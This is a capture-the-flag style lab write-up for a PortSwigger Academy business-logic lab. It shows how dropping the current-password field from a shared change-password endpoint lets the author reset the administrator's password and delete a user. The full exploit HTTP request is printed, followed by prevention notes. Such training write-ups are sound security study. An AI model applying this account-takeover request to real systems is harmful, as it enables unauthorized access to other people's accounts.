# Lab 07 — Weak isolation on dual-use endpoint

![Status: Solved](../../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Business Logic](../../assets/badges/Category-business-logic.svg)
![Difficulty: Practitioner](../../assets/badges/Difficulty-Practitioner.svg)

[Italiano](../../business-logic/07-weak-isolation-on-dual-use-endpoint.md) · **English** · [Module index](README.md) · [Main index](../../README.en.md) · [Cheatsheet](../cheatsheets/)

| Field | Detail |
| :--- | :--- |
| **Status** | Solved |
| **Difficulty** | Practitioner |
| **Time spent** | 3 min 12 s |
| **Session note** | Removed current-password check; direct password change on administrator |
| **Tool** | Burp Suite (Repeater) |
| **Class** | Broken Access Control / Logic Flaw (CWE-285, CWE-840) |

## Summary

`POST /my-account/change-password` was used by both users and admins. If
`current-password` was missing, the server thought the request came from an
admin. I removed that parameter, changed `username` from `wiener` to
`administrator`, set a password of mine and deleted `carlos` from the admin
panel.

## Mechanism & Attack

- **Observation:** the server changed the password even without the current one.
- **Setup:** in Repeater, on `POST /my-account/change-password`, I removed
  `current-password`, set `username=administrator` and the same password in
  `new-password-1` and `new-password-2`. Then I logged in as `administrator`
  and deleted `carlos` from `/admin`.

```http
POST /my-account/change-password HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded

csrf=<csrf-token>&username=administrator&new-password-1=<new-password>&new-password-2=<new-password>

# Next steps:
# 1. Log in as administrator with <new-password>
# 2. Open /admin -> Delete carlos
```

## Prevention & VDP Notes

- Keep the user's password change and the admin's reset separate, and check
  role and identity from the session, never from a parameter that is or
  isn't there.
